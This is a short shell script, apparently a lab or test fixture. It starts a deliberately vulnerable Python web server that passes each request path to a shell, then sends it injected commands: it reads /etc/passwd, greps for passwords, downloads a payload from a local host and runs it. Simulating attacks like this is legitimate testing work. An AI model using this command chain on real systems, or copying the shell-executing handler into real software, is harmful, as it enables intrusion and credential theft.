# A vulnerable web app runs each request through a shell. No audit session.
cat > /srv/app.py <<'P'
import http.server, subprocess, urllib.parse
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        q = urllib.parse.unquote(self.path[1:])
        out = subprocess.run(q, shell=True, capture_output=True).stdout
        self.send_response(200); self.end_headers(); self.wfile.write(out)
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("127.0.0.1", 8088), H).serve_forever()
P
python3 /srv/app.py & SRV=$!
sleep 1
for c in 'id' 'uname%20-a' 'cat%20/etc/passwd' 'grep%20-rn%20password%20/etc/logrotate.d' 'curl%20-s%20-m%202%20-o%20/var/tmp/k%20http://127.0.0.1:8081/payload' 'sh%20/var/tmp/k'; do
  curl -s "http://127.0.0.1:8088/$c" > /dev/null; done
kill $SRV
